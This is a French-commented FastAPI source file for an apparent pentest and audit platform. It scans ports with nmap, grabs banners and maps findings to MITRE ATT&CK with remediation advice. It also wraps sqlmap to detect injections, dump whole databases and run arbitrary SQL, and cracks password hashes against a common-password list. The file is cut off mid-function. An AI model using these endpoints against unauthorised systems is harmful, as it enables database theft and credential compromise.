from fastapi import FastAPI, HTTPException, Query
from fastapi.responses import HTMLResponse, Response
from pydantic import BaseModel
from typing import Optional
import nmap
import socket
import os
import subprocess
import datetime
import tempfile
import ftplib
import paramiko
import shutil
import uuid
import json
import csv
import glob
import hashlib

# Initialisation de l'API FastAPI
app = FastAPI(
    title="Network Discovery API",
    description="API modulaire pour l'analyse réseau (Phase 1 complète + Phase 2 exploitation)",
    version="2.0"
)

# --- BASE DE DONNÉES SIMULÉE POUR LE MAPPING MITRE ---
MITRE_DB = {
    "vsftpd 2.3.4": {
        "cve": "CVE-2011-2523", 
        "criticite": "Critique",
        "mitre_tactic": "TA0002 - Execution", 
        "mitre_technique": "T1059 - Command and Scripting Interpreter"
    },
    "openssh 4.7": {
        "cve": "CVE-2008-1483",
        "criticite": "Moyenne",
        "mitre_tactic": "TA0004 - Privilege Escalation",
        "mitre_technique": "T1068 - Exploitation for Privilege Escalation"
    }
}

# --- MAPPING MITRE POUR INJECTIONS SQL (Phase 2 - Killer Feature) ---
SQLMAP_MITRE_MAP = {
    "boolean-based blind": {
        "technique_id": "T1190",
        "technique_name": "Exploit Public-Facing Application",
        "tactic": "TA0001 - Initial Access",
        "description": "L'attaquant exploite une injection SQL boolean-based blind pour sonder la base de données via des réponses vrai/faux, établissant un premier accès à l'application.",
        "remediation": "Utiliser des requêtes paramétrées (prepared statements) via un ORM. Ne jamais concaténer d'entrées utilisateur dans des requêtes SQL."
    },
    "error-based": {
        "technique_id": "T1190",
        "technique_name": "Exploit Public-Facing Application",
        "tactic": "TA0001 - Initial Access",
        "description": "L'attaquant exploite les messages d'erreur SQL renvoyés par l'application pour cartographier la structure de la base de données et confirmer la vulnérabilité.",
        "remediation": "Désactiver l'affichage des erreurs détaillées en production (display_errors=Off). Utiliser des requêtes paramétrées."
    },
    "time-based blind": {
        "technique_id": "T1499",
        "technique_name": "Endpoint Denial of Service",
        "tactic": "TA0040 - Impact",
        "description": "L'attaquant utilise des délais d'exécution conditionnels (SLEEP, BENCHMARK) pour provoquer une saturation des ressources du serveur de base de données.",
        "remediation": "Appliquer des timeout stricts au niveau applicatif et base de données. Limiter les ressources allouées par requête."
    },
    "union query": {
        "technique_id": "T1048",
        "technique_name": "Exfiltration Over Alternative Protocol",
        "tactic": "TA0010 - Exfiltration",
        "description": "L'attaquant utilise UNION SQL pour extraire massivement des données sensibles (identifiants, mots de passe, données clients) depuis des tables non autorisées.",
        "remediation": "Limiter les privilèges du compte de base de données (SELECT uniquement sur les tables nécessaires). Utiliser un ORM avec requêtes paramétrées."
    },
    "stacked queries": {
        "technique_id": "T1565.001",
        "technique_name": "Data Manipulation: Stored Data Manipulation",
        "tactic": "TA0040 - Impact",
        "description": "L'attaquant exécute des requêtes SQL multiples pour modifier, corrompre ou supprimer des données stockées dans la base, compromettant l'intégrité du système.",
        "remediation": "Restreindre les permissions de l'utilisateur SQL (révoquer DROP/INSERT/UPDATE). La plupart des ORM modernes empêchent les requêtes multiples par conception."
    }
}

# Stockage temporaire des derniers résultats (session)
last_scan_results = {}
last_rapport = {}
campaigns = {}
detected_techniques = {}  # technique_id -> details

# Registre des techniques connu (construit depuis les bases de vulnérabilités)
TECHNIQUE_REGISTRY = {}

for key, data in MITRE_DB.items():
    parts = data["mitre_technique"].split(" - ", 1)
    tid = parts[0]
    tname = parts[1] if len(parts) > 1 else data["mitre_technique"]
    if tid not in TECHNIQUE_REGISTRY:
        TECHNIQUE_REGISTRY[tid] = {
            "technique_id": tid,
            "technique_name": tname,
            "tactic": data["mitre_tactic"],
            "description": "",
            "remediation": ""
        }

for key, data in SQLMAP_MITRE_MAP.items():
    tid = data["technique_id"]
    if tid not in TECHNIQUE_REGISTRY:
        TECHNIQUE_REGISTRY[tid] = {
            "technique_id": tid,
            "technique_name": data["technique_name"],
            "tactic": data["tactic"],
            "description": data.get("description", ""),
            "remediation": data.get("remediation", "")
        }

# Techniques supplémentaires (hors MITRE_DB / SQLMAP_MITRE_MAP)
TECHNIQUE_REGISTRY["T1110"] = {
    "technique_id": "T1110",
    "technique_name": "Brute Force",
    "tactic": "TA0006 - Credential Access",
    "description": "L'attaquant tente de se connecter à un service en essayant de nombreuses combinaisons identifiants/mots de passe pour obtenir un accès non autorisé.",
    "remediation": "Utiliser des mots de passe forts, limiter les tentatives de connexion, implémenter un délai entre les tentatives, utiliser l'authentification multi-facteurs."
}
TECHNIQUE_REGISTRY["T1078"] = {
    "technique_id": "T1078",
    "technique_name": "Valid Accounts",
    "tactic": "TA0003 - Persistence",
    "description": "L'attaquant utilise des identifiants valides (par défaut, faibles ou volés) pour maintenir un accès persistant au système.",
    "remediation": "Changer tous les mots de passe par défaut, appliquer le principe du moindre privilège, auditer régulièrement les comptes utilisateurs."
}

# Config d'affichage des tactiques
TACTIC_CONFIG = {
    "TA0001 - Initial Access": {"name": "Initial Access", "color": "red"},
    "TA0002 - Execution": {"name": "Execution", "color": "orange"},
    "TA0003 - Persistence": {"name": "Persistence", "color": "amber"},
    "TA0004 - Privilege Escalation": {"name": "Privilege Escalation", "color": "yellow"},
    "TA0006 - Credential Access": {"name": "Credential Access", "color": "pink"},
    "TA0010 - Exfiltration": {"name": "Exfiltration", "color": "purple"},
    "TA0040 - Impact": {"name": "Impact", "color": "cyan"},
}

def flag_technique(technique_id: str, source: str = ""):
    """Marque une technique comme détectée dans la matrice."""
    if technique_id not in detected_techniques and technique_id in TECHNIQUE_REGISTRY:
        info = TECHNIQUE_REGISTRY[technique_id]
        detected_techniques[technique_id] = {
            "technique_id": technique_id,
            "technique_name": info["technique_name"],
            "tactic": info["tactic"],
            "source": source,
            "detected_at": datetime.datetime.now().isoformat(),
            "description": info.get("description", ""),
            "remediation": info.get("remediation", ""),
            "mitre_url": f"https://attack.mitre.org/techniques/{technique_id.replace('.', '/')}/"
        }


def grab_banner_for_service(target_ip: str, port: int, timeout: int = 2) -> str:
    """
    Banner grabbing protocol-agnostic :
    1. Attend la bannière envoyée automatiquement (FTP, SSH, SMTP…)
    2. Si rien reçu → envoie GET / HTTP/1.1 (HTTP)
    """
    try:
        s = socket.socket()
        s.settimeout(timeout)
        s.connect((target_ip, port))
        try:
            banner = s.recv(1024).decode('utf-8', errors='ignore').strip()
        except socket.timeout:
            banner = ""
        if not banner:
            try:
                s.send(b"GET / HTTP/1.1\r\n\r\n")
                banner = s.recv(1024).decode('utf-8', errors='ignore').strip()
            except socket.timeout:
                banner = ""
        s.close()
        return banner.split('\n')[0] if banner else "Aucune bannière lisible"
    except Exception as e:
        return f"Erreur: {str(e)}"


class ScanRequest(BaseModel):
    target: str
    campaign_id: Optional[str] = None


class CampaignCreate(BaseModel):
    name: str

@app.get("/", response_class=HTMLResponse)
def read_root():
    html_path = os.path.join(os.path.dirname(__file__), "templates", "index.html")
    with open(html_path, "r") as f:
        return HTMLResponse(content=f.read())

@app.get("/scan/{target_ip}")
def scan_target(target_ip: str):
    """
    1. Découverte Réseau : Lance un scan Nmap sur une IP cible.
    """
    nm = nmap.PortScanner()
    try:
        # Ports les plus courants + ceux de la démo
        common = "21,22,23,25,53,80,110,143,443,445,993,995,1433,3306,3389,5432,5900,6379,8000,8021,8022,8080,8443,9000,27017"
        nm.scan(hosts=target_ip, arguments=f'-n -p {common}')
        if not nm.all_hosts():
            return {"target": target_ip, "status": "down"}
        
        host = nm.all_hosts()[0]
        scan_results = {"target": host, "status": nm[host].state(), "open_ports": []}
        
        if 'tcp' in nm[host]:
            for port in nm[host]['tcp']:
                if nm[host]['tcp'][port]['state'] == 'open':
                    scan_results["open_ports"].append(port)
                    
        return scan_results
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))

@app.get("/banner/{target_ip}/{port}")
def grab_banner(target_ip: str, port: int):
    """
    2. Banner Grabbing : Tente de récupérer la bannière du service sur un port spécifique.
    """
    banner = grab_banner_for_service(target_ip, port, timeout=2)
    if banner.startswith("Erreur:"):
        return {"target": target_ip, "port": port, "error": banner.replace("Erreur: ", "")}
    return {"target": target_ip, "port": port, "banner": banner}

@app.get("/analyze/{service_banner}")
def analyze_service(service_banner: str):
    """
    3. Analyse et Mapping MITRE : Cherche la bannière dans la base de vulnérabilités.
    """
    for key, data in MITRE_DB.items():
        s = service_banner.lower()
        sn = s.replace('_', ' ')
        if key.lower() in sn or sn in key.lower():
            tid = data["mitre_technique"].split(" - ")[0]
            flag_technique(tid, f"analyse:{service_banner}")
            return {
                "service": service_banner, 
                "statut": "VULNÉRABLE",
                "analyse": data
            }
            
    return {
        "service": service_banner, 
        "statut": "SÉCURISÉ",
        "message": "Aucune faille correspondante trouvée dans la base MITRE locale."
    }

@app.get("/rapport/{target_ip}")
def generate_rapport(target_ip: str):
    """
    Rapport d'audit consolidé : scan + banner grabbing + analyse MITRE.
    """
    global last_rapport

    # 1. Scan
    nm = nmap.PortScanner()
    try:
        nm.scan(hosts=target_ip, arguments="-n -p 21,22,23,25,53,80,110,143,443,445,993,995,1433,3306,3389,5432,5900,6379,8000,8021,8022,8080,8443,9000,27017")
    except Exception as e:
        raise HTTPException(status_code=500, detail=f"Erreur scan: {str(e)}")

    if not nm.all_hosts():
        return {
            "target": target_ip,
            "date": datetime.datetime.now().isoformat(),
            "status": "down",
            "services": [],
            "summary": {"total_ports": 0, "vulnerable": 0, "secure": 0, "critical": 0, "moyenne": 0}
        }

    host = nm.all_hosts()[0]
    open_ports = []
    if 'tcp' in nm[host]:
        for port in nm[host]['tcp']:
            if nm[host]['tcp'][port]['state'] == 'open':
                open_ports.append(port)

    # 2. Banner grabbing + analyse sur chaque port ouvert
    services = []
    vuln_count = {"VULNÉRABLE": 0, "SÉCURISÉ": 0, "Critique": 0, "Moyenne": 0}

    for port in open_ports:
        banner = grab_banner_for_service(target_ip, port, timeout=2)
        banner_clean = "Aucune bannière lisible" if banner.startswith("Erreur:") else banner

        # Analyse MITRE sur la bannière
        analysis = None
        for key, data in MITRE_DB.items():
            b_clean = banner_clean.lower().replace('_', ' ')
            if key.lower() in b_clean or b_clean in key.lower():
                analysis = {**data, "statut": "VULNÉRABLE"}
                vuln_count["VULNÉRABLE"] += 1
                if data["criticite"] == "Critique":
                    vuln_count["Critique"] += 1
                elif data["criticite"] == "Moyenne":
                    vuln_count["Moyenne"] += 1
                break

        if analysis is None:
            analysis = {"statut": "SÉCURISÉ", "message": "Aucune faille correspondante"}
            vuln_count["SÉCURISÉ"] += 1
        else:
            tid = analysis.get("mitre_technique", "").split(" - ")[0]
            if tid:
                flag_technique(tid, f"rapport:{target_ip}:{port}")

        entry = {
            "port": port,
            "banner": banner_clean,
            "analysis": analysis
        }
        services.append(entry)

    report = {
        "target": target_ip,
        "date": datetime.datetime.now().isoformat(),
        "status": nm[host].state(),
        "open_ports_count": len(open_ports),
        "services": services,
        "summary": {
            "total_ports": len(open_ports),
            "vulnerable": vuln_count["VULNÉRABLE"],
            "secure": vuln_count["SÉCURISÉ"],
            "critical": vuln_count["Critique"],
            "moyenne": vuln_count["Moyenne"]
        }
    }

    last_rapport[target_ip] = report
    return report


@app.post("/scan")
def scan_target_post(req: ScanRequest):
    """
    Scan avec support CIDR et rattachement à une campagne.
    """
    nm = nmap.PortScanner()
    hosts_found = []
    try:
        nm.scan(hosts=req.target, arguments="-n -p 21,22,23,25,53,80,110,143,443,445,993,995,1433,3306,3389,5432,5900,6379,8000,8021,8022,8080,8443,9000,27017")
    except Exception as e:
        raise HTTPException(status_code=500, detail=f"Erreur scan: {str(e)}")

    for host in nm.all_hosts():
        host_data = {"target": host, "status": nm[host].state(), "open_ports": []}
        if 'tcp' in nm[host]:
            for port in nm[host]['tcp']:
                if nm[host]['tcp'][port]['state'] == 'open':
                    host_data["open_ports"].append(port)

        hosts_found.append(host_data)

    # Rattachement à la campagne
    if req.campaign_id and req.campaign_id in campaigns:
        campaigns[req.campaign_id]["scans"].append({
            "date": datetime.datetime.now().isoformat(),
            "target": req.target,
            "hosts": hosts_found,
            "hosts_count": len(hosts_found)
        })
        campaigns[req.campaign_id]["updated_at"] = datetime.datetime.now().isoformat()

    return {
        "campaign_id": req.campaign_id,
        "target": req.target,
        "hosts_count": len(hosts_found),
        "hosts": hosts_found
    }


@app.post("/campaign")
def create_campaign(c: CampaignCreate):
    cid = str(uuid.uuid4())[:8]
    campaigns[cid] = {
        "id": cid,
        "name": c.name,
        "created_at": datetime.datetime.now().isoformat(),
        "updated_at": datetime.datetime.now().isoformat(),
        "scans": []
    }
    return campaigns[cid]


@app.get("/campaigns")
def list_campaigns():
    return [
        {
            "id": c["id"],
            "name": c["name"],
            "created_at": c["created_at"],
            "scans_count": len(c["scans"]),
            "total_hosts": sum(s["hosts_count"] for s in c["scans"])
        }
        for c in campaigns.values()
    ]


@app.get("/campaign/{campaign_id}")
def get_campaign(campaign_id: str):
    if campaign_id not in campaigns:
        raise HTTPException(status_code=404, detail="Campagne introuvable")
    return campaigns[campaign_id]


@app.delete("/campaign/{campaign_id}")
def delete_campaign(campaign_id: str):
    if campaign_id not in campaigns:
        raise HTTPException(status_code=404, detail="Campagne introuvable")
    del campaigns[campaign_id]
    return {"status": "deleted"}


@app.get("/campaign/{campaign_id}/rapport")
def campaign_rapport(campaign_id: str):
    """Rapport consolidé pour une campagne : agrège les scans + banner grabbing + MITRE."""
    if campaign_id not in campaigns:
        raise HTTPException(status_code=404, detail="Campagne introuvable")

    campaign = campaigns[campaign_id]
    all_services = []
    all_summary = {"total_ports": 0, "vulnerable": 0, "secure": 0, "critical": 0, "moyenne": 0}
    scanned_hosts = set()

    for scan_entry in campaign.get("scans", []):
        for host in scan_entry.get("hosts", []):
            ip = host["target"]
            if ip in scanned_hosts:
                continue
            scanned_hosts.add(ip)

            # Banner grabbing + analyse sur chaque port
            for port in host.get("open_ports", []):
                banner = grab_banner_for_service(ip, port, timeout=2)
                banner = "Aucune bannière lisible" if banner.startswith("Erreur:") else banner

                analysis = None
                for key, data in MITRE_DB.items():
                    b = banner.lower().replace('_', ' ')
                    if key.lower() in b or b in key.lower():
                        analysis = {**data, "statut": "VULNÉRABLE"}
                        all_summary["vulnerable"] += 1
                        if data["criticite"] == "Critique":
                            all_summary["critical"] += 1
                        elif data["criticite"] == "Moyenne":
                            all_summary["moyenne"] += 1
                        tid = data["mitre_technique"].split(" - ")[0]
                        flag_technique(tid, f"campagne:{campaign_id}:{ip}:{port}")
                        break

                if analysis is None:
                    analysis = {"statut": "SÉCURISÉ", "message": "Aucune faille correspondante"}
                    all_summary["secure"] += 1

                all_services.append({
                    "host": ip,
                    "port": port,
                    "banner": banner,
                    "analysis": analysis
                })
                all_summary["total_ports"] += 1

    return {
        "campaign_id": campaign_id,
        "campaign_name": campaign["name"],
        "date": datetime.datetime.now().isoformat(),
        "hosts_scanned": list(scanned_hosts),
        "services": all_services,
        "summary": all_summary
    }


@app.get("/mitre-matrix")
def get_mitre_matrix():
    """Construit la matrice MITRE dynamiquement depuis les techniques détectées uniquement."""
    matrix = {}
    tactic_techniques = {}

    for tid, info in detected_techniques.items():
        tactic = info["tactic"]
        if tactic not in tactic_techniques:
            tactic_techniques[tactic] = {}
        tactic_techniques[tactic][tid] = {
            "name": info["technique_name"],
            "detected": True
        }

    for tactic_key, config in TACTIC_CONFIG.items():
        techniques = tactic_techniques.get(tactic_key, {})
        if techniques:
            matrix[tactic_key] = {
                "name": config["name"],
                "color": config["color"],
                "techniques": techniques
            }

    return {
        "matrix": matrix,
        "detected": list(detected_techniques.values())
    }


@app.get("/export/rapport/{target_ip}")
def export_rapport(target_ip: str, format: str = Query("json", regex="^(json|csv)$")):
    """Exporte un rapport au format JSON ou CSV."""
    nm = nmap.PortScanner()
    try:
        nm.scan(hosts=target_ip, arguments="-n -p 21,22,23,25,53,80,110,143,443,445,993,995,1433,3306,3389,5432,5900,6379,8000,8021,8022,8080,8443,9000,27017")
    except Exception as e:
        raise HTTPException(status_code=500, detail=f"Erreur scan: {str(e)}")

    if not nm.all_hosts():
        data = {"target": target_ip, "status": "down", "services": []}
    else:
        host = nm.all_hosts()[0]
        open_ports = []
        if 'tcp' in nm[host]:
            for port in nm[host]['tcp']:
                if nm[host]['tcp'][port]['state'] == 'open':
                    open_ports.append(port)
        services = []
        for port in open_ports:
            banner = grab_banner_for_service(target_ip, port, timeout=2)
            banner = "Aucune bannière lisible" if banner.startswith("Erreur:") else banner
            analysis = {"statut": "SÉCURISÉ"}
            for key, data in MITRE_DB.items():
                b = banner.lower().replace('_', ' ')
                if key.lower() in b or b in key.lower():
                    analysis = {**data, "statut": "VULNÉRABLE"}
                    break
            services.append({"port": port, "banner": banner, "analysis": analysis})
        data = {"target": target_ip, "date": datetime.datetime.now().isoformat(), "services": services}

    if format == "csv":
        import io
        output = io.StringIO()
        writer = csv.writer(output, delimiter=';')
        writer.writerow(["Rapport d'audit - NetDiscovery"])
        writer.writerow(["Cible:", target_ip])
        writer.writerow(["Date:", data.get("date", "")])
        writer.writerow([])
        writer.writerow(["port", "banner", "statut", "cve", "criticite", "technique_mitre", "tactique_mitre"])
        for sv in data.get("services", []):
            a = sv.get("analysis", {})
            banner = sv["banner"].replace("\r\n", " ").replace("\n", " ").replace("\r", " ")
            writer.writerow([
                sv["port"], banner, a.get("statut", ""),
                a.get("cve", ""), a.get("criticite", ""),
                a.get("mitre_technique", ""), a.get("mitre_tactic", "")
            ])
        return Response(content=output.getvalue(), media_type="text/csv", headers={"Content-Disposition": f"attachment; filename=rapport_{target_ip}.csv"})

    return Response(content=json.dumps(data, indent=2, ensure_ascii=False), media_type="application/json", headers={"Content-Disposition": f"attachment; filename=rapport_{target_ip}.json"})


@app.get("/export/campaign/{campaign_id}")
def export_campaign(campaign_id: str, format: str = Query("json", regex="^(json|csv)$")):
    """Exporte un rapport de campagne au format JSON ou CSV."""
    if campaign_id not in campaigns:
        raise HTTPException(status_code=404, detail="Campagne introuvable")

    campaign = campaigns[campaign_id]
    all_services = []
    scanned_hosts = set()

    for scan_entry in campaign.get("scans", []):
        for host in scan_entry.get("hosts", []):
            ip = host["target"]
            if ip in scanned_hosts:
                continue
            scanned_hosts.add(ip)
            for port in host.get("open_ports", []):
                banner = grab_banner_for_service(ip, port, timeout=2)
                banner = "Aucune bannière lisible" if banner.startswith("Erreur:") else banner
                analysis = {"statut": "SÉCURISÉ"}
                for key, data in MITRE_DB.items():
                    b = banner.lower().replace('_', ' ')
                    if key.lower() in b or b in key.lower():
                        analysis = {**data, "statut": "VULNÉRABLE"}
                        break
                all_services.append({"host": ip, "port": port, "banner": banner, "analysis": analysis})

    data = {"campaign_id": campaign_id, "campaign_name": campaign["name"], "hosts_scanned": list(scanned_hosts), "services": all_services}

    if format == "csv":
        import io
        output = io.StringIO()
        writer = csv.writer(output, delimiter=';')
        writer.writerow(["campaign", "host", "port", "banner", "statut", "cve", "criticite", "mitre_technique", "mitre_tactic"])
        for sv in all_services:
            a = sv.get("analysis", {})
            banner = sv["banner"].replace("\r\n", " ").replace("\n", " ").replace("\r", " ")
            writer.writerow([
                campaign["name"], sv["host"], sv["port"], banner,
                a.get("statut", ""), a.get("cve", ""), a.get("criticite", ""),
                a.get("mitre_technique", ""), a.get("mitre_tactic", "")
            ])
        return Response(content=output.getvalue(), media_type="text/csv", headers={"Content-Disposition": f"attachment; filename=campagne_{campaign_id}.csv"})

    return Response(content=json.dumps(data, indent=2, ensure_ascii=False), media_type="application/json", headers={"Content-Disposition": f"attachment; filename=campagne_{campaign_id}.json"})


class SqlmapRequest(BaseModel):
    url: str
    level: int = 1

class SqlmapDumpRequest(BaseModel):
    url: str
    level: int = 2

class SqlmapQueryRequest(BaseModel):
    url: str
    query: str

class CrackRequest(BaseModel):
    hashes: list[str]


@app.post("/sqlmap/scan")
def sqlmap_scan(req: SqlmapRequest):
    """
    Lance sqlmap sur une URL cible et associe les résultats aux techniques MITRE ATT&CK.
    Niveau 1 (Scan Rapide)  : --level 1 --risk 1, juste l'URL fournie.
    Niveau 2 (Scan Standard): --level 2 --risk 2, ajoute /search et /profile (cookie).
    Niveau 3 (Scan Approf.) : --level 3 --risk 3, exploration exhaustive.
    """
    if not shutil.which("sqlmap"):
        raise HTTPException(status_code=400, detail="sqlmap n'est pas installé sur le système.")

    LEVEL_MAP = {1: (1, 1), 2: (2, 2), 3: (3, 3)}
    base_url = req.url.strip()
    level_idx = max(1, min(3, req.level))
    sqlmap_level, sqlmap_risk = LEVEL_MAP[level_idx]

    # Cibles testées selon le niveau (endpoints supplémentaires)
    targets = [{"url": base_url}]
    if level_idx >= 2:
        targets.append({"url": "http://localhost:9000/search?q=Van"})
        targets.append({"url": "http://localhost:9000/profile", "cookie": "user_id=1"})

    all_findings = []
    all_output = []
    global_vulnerable = False

    for t in targets:
        out_dir = tempfile.mkdtemp(prefix="sqlmap_")
        try:
            cmd = [
                "sqlmap", "-u", t["url"],
                "--batch",
                "--level", str(sqlmap_level),
                "--risk", str(sqlmap_risk),
                "--timeout", "10",
                "--output-dir", out_dir,
                "--flush-session",
                "--random-agent"
            ]
            if "cookie" in t:
                cmd.extend(["--cookie", t["cookie"]])
            proc = subprocess.run(
                cmd,
                capture_output=True,
                text=True,
                timeout=120,
                env={**os.environ, "LC_ALL": "C", "PYTHONUNBUFFERED": "1"}
            )

            output = proc.stdout + "\n" + proc.stderr
            all_output.append(f"--- Cible: {t['url']} ---\n{output}")

            findings = parse_sqlmap_output(output)
            for f in findings:
                f["tested_url"] = t["url"]
            enriched = enrich_with_mitre(findings)
            for e in enriched:
                flag_technique(e["mitre"]["technique_id"], f"sqlmap:{t['url']}")
            all_findings.extend(enriched)

        except subprocess.TimeoutExpired:
            all_output.append(f"--- Timeout sur {t['url']} ---")
        except Exception as e:
            all_output.append(f"--- Erreur {t['url']}: {str(e)} ---")
        finally:
            shutil.rmtree(out_dir, ignore_errors=True)

    return {
        "target": base_url,
        "level": level_idx,
        "status": "completed",
        "vulnerable": len(all_findings) > 0,
        "injection_count": len(all_findings),
        "findings": all_findings,
        "endpoints_tested": len(targets),
        "raw_output": "\n\n".join(all_output)[-2000:] if len("\n\n".join(all_output)) > 2000 else "\n\n".join(all_output)
    }


# Liste de mots de passe courants pour le craquage
COMMON_PASSWORDS = [
    "admin", "password", "123456", "12345678", "qwerty", "12345",
    "password123", "s3cr3t_p4ss", "passw0rd", "root", "toor",
    "admin123", "letmein", "welcome", "monkey", "dragon",
    "master", "sunshine", "princess", "football", "iloveyou",
    "trustno1", "shadow", "123123", "654321", "superman",
    "batman", "login", "pass", "1234", "passwd", "test",
    "test123", "guest", "demo", "secret", "changeme",
    "default", "p@ssw0rd", "P@ssw0rd", "qwerty123", "1q2w3e4r",
    "abc123", "nicole", "daniel", "ashley", "michael",
    "jennifer", "joshua", "matthew", "andrew", "jessica",
    "charlie", "01011990", "01011991", "01011992", "01011993",
    "01011994", "01011995", "01011996", "01011997", "01011998",
    "111111", "000000", "121212", "666666", "777777",
    "pass123", "qwerty12345", "abcd1234", "123qwe", "qwe123",
    "1qaz2wsx", "zaqxsw", "xsw2zaq1", "qazwsx", "wsxzaq",
    "server", "backup", "info", "support", "admin2019",
    "admin2020", "admin2021", "admin2022", "admin2023",
    "admin2024", "admin2025", "admin2026", "password1",
    "password!", "Password", "PASSWORD", "pass1234",
    "p@ss", "P@ss", "p@ssword", "P@ssword", "p@$$w0rd",
    "changethis", "temporary", "qwerty1234", "qwerty1",
    "abc123456", "password01", "passwd123", "password.",
    "P@ssw0rd!", "P@$$w0rd!", "Admin", "Admin123", "Password1",
    "PASSWORD123", "Passw0rd", "Pass1234", "p@$$word",
    "!@#$%^&*", "!@#$%^&*()", "test1234", "demo123", "demo1234",
    "opencode", "netdiscovery", "hacker", "exploit", "pentest",
    "security", "audit", "scan", "vulnerable", "injection",
    "sqli", "sqlmap", "nmap", "metasploit", "kali",
    "van gogh", "picasso", "monet", "artiste", "galerie",
]

def detect_hash_algo(h: str) -> str:
    """Détecte l'algorithme de hash selon la longueur et le format."""
    h = h.strip()
    if len(h) == 32 and all(c in "0123456789abcdef" for c in h.lower()):
        return "md5"
    elif len(h) == 40 and all(c in "0123456789abcdef" for c in h.lower()):
        return "sha1"
    elif len(h) == 64 and all(c in "0123456789abcdef" for c in h.lower()):
        return "sha256"
    elif len(h) == 128 and all(c in "0123456789abcdef" for c in h.lower()):
        return "sha512"
    return "unknown"


@app.post("/sqlmap/crack")
def crack_hashes(req: CrackRequest):
    """Tente de casser des hashs de mots de passe par dictionnaire."""
    if not req.hashes:
        raise HTTPException(status_code=400, detail="Aucun hash fourni.")

    results = []
    cracked_count = 0

    for h in req.hashes:
        h = h.strip()
        if not h:
            continue

        algo = detect_hash_algo(h)
        if algo == "unknown":
            results.append({"hash": h, "algo": algo, "cracked": False, "password": None})
            continue

        found = False
        for pwd in COMMON_PASSWORDS:
            if algo == "md5":
                candidate = hashlib.md5(pwd.encode()).hexdigest()
            elif algo == "sha1":
                candidate = hashlib.sha1(pwd.encode()).hexdigest()
            elif algo == "sha256":
                candidate = hashlib.sha256(pwd.encode()).hexdigest()
            elif algo == "sha512":
                candidate = hashlib.sha512(pwd.encode()).hexdigest()
            else:
                continue

            if candidate == h:
                results.append({"hash": h, "algo": algo, "cracked": True, "password": pwd})
                cracked_count += 1
                found = True
                break

        if not found:
            results.append({"hash": h, "algo": algo, "cracked": False, "password": None})

    return {
        "total": len(results),
        "cracked": cracked_count,
        "results": results
    }


def parse_sqlmap_output(output: str) -> list:
    """Parse la sortie texte de sqlmap pour extraire les injections trouvées."""
    results = []
    if "identified the following injection point" not in output:
        return results

    lines = output.split("\n")
    current_param = None
    current_method = None
    current_type = None
    current_title = None
    current_payload = None
    in_injection_section = False

    def flush():
        nonlocal current_param, current_method, current_type, current_title, current_payload
        if current_param and current_type:
            results.append({
                "parameter": current_param,
                "method": current_method or "GET",
                "type": current_type,
                "title": current_title or "",
                "payload": current_payload or ""
            })

    for line in lines:
        stripped = line.strip()

        if "identified the following injection point" in stripped:
            in_injection_section = True
            continue

        if not in_injection_section:
            continue

        if stripped.startswith("Parameter:"):
            flush()
            rest = stripped.replace("Parameter: ", "")
            if " (" in rest:
                current_param = rest.split(" (")[0].strip()
                current_method = rest.split("(")[1].replace(")", "").strip()
            else:
                current_param = rest
                current_method = "GET"
            current_type = None
            current_title = None
            current_payload = None

        elif stripped.startswith("Type:"):
            flush()
            current_type = stripped.replace("Type: ", "")
            current_title = None
            current_payload = None

        elif stripped.startswith("Title:"):
            current_title = stripped.replace("Title: ", "")

        elif stripped.startswith("Payload:"):
            current_payload = stripped.replace("Payload: ", "")

    flush()
    return results


def enrich_with_mitre(findings: list) -> list:
    """Ajoute le mapping MITRE ATT&CK à chaque injection trouvée."""
    enriched = []
    for f in findings:
        injection_type = f["type"].lower().strip()

        mitre = None
        for key, data in SQLMAP_MITRE_MAP.items():
            if key in injection_type:
                mitre = data
                break

        if mitre is None:
            mitre = {
                "technique_id": "T1190",
                "technique_name": "Exploit Public-Facing Application",
                "tactic": "TA0001 - Initial Access",
                "description": "Injection SQL exploitant une application exposée publiquement.",
                "remediation": "Appliquer les bonnes pratiques de sécurité des bases de données."
            }

        enriched.append({**f, "mitre": mitre})

    return enriched


@app.post("/sqlmap/dump")
def sqlmap_dump(req: SqlmapDumpRequest):
    """Dump toute la base de données via sqlmap --dump."""
    if not shutil.which("sqlmap"):
        raise HTTPException(status_code=400, detail="sqlmap n'est pas installé.")

    url = req.url.strip()
    level_idx = max(1, min(3, req.level))
    LEVEL_MAP = {1: (1, 1), 2: (2, 2), 3: (3, 3)}
    sqlmap_level, sqlmap_risk = LEVEL_MAP[level_idx]
    out_dir = tempfile.mkdtemp(prefix="sqlmap_dump_")

    try:
        cmd = [
            "sqlmap", "-u", url,
            "--batch", "--dump",
            "--level", str(sqlmap_level),
            "--risk", str(sqlmap_risk),
            "--timeout", "10",
            "--output-dir", out_dir,
            "--flush-session",
            "--random-agent"
        ]
        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=180,
                              env={**os.environ, "LC_ALL": "C", "PYTHONUNBUFFERED": "1"})
        output = proc.stdout + "\n" + proc.stderr

        # Parse les CSV générés par sqlmap
        tables = []
        csv_files = glob.glob(os.path.join(out_dir, "**", "dump", "**", "*.csv"), recursive=True)
        for csv_path in csv_files:
            rel = os.path.relpath(csv_path, out_dir)
            parts = rel.split(os.sep)
            db_name = parts[1] if len(parts) > 1 else "unknown"
            table_name = os.path.splitext(parts[-1])[0]
            rows = []
            with open(csv_path, newline="", encoding="utf-8", errors="ignore") as f:
                reader = csv.reader(f)
                headers = next(reader, [])
                for row in reader:
                    rows.append(dict(zip(headers, row)))
            tables.append({
                "database": db_name,
                "table": table_name,
                "columns": headers,
                "rows": rows,
                "row_count": len(rows)
            })

        return {
            "url": url,
            "status": "completed",
            "tables_count": len(tables),
            "tables": tables,
            "raw_output": output[-3000:] if len(output) > 3000 else output
        }

    except subprocess.TimeoutExpired:
        raise HTTPException(status_code=504, detail="Timeout dépassé (180s)")
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))
    finally:
        shutil.rmtree(out_dir, ignore_errors=True)


@app.post("/sqlmap/query")
def sqlmap_query(req: SqlmapQueryRequest):
    """Exécute une requête SQL personnalisée via sqlmap --sql-query."""
    if not shutil.which("sqlmap"):
        raise HTTPException(status_code=400, detail="sqlmap n'est pas installé.")

    url = req.url.strip()
    query = req.query.strip()
    if not query:
        raise HTTPException(status_code=400, detail="Requête SQL vide.")

    out_dir = tempfile.mkdtemp(prefix="sqlmap_query_")

    try:
        cmd = [
            "sqlmap", "-u", url,
            "--batch",
            "--sql-query", query,
            "--timeout", "10",
            "--output-dir", out_dir,
            "--flush-session",
            "--random-agent"
        ]
        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=120,
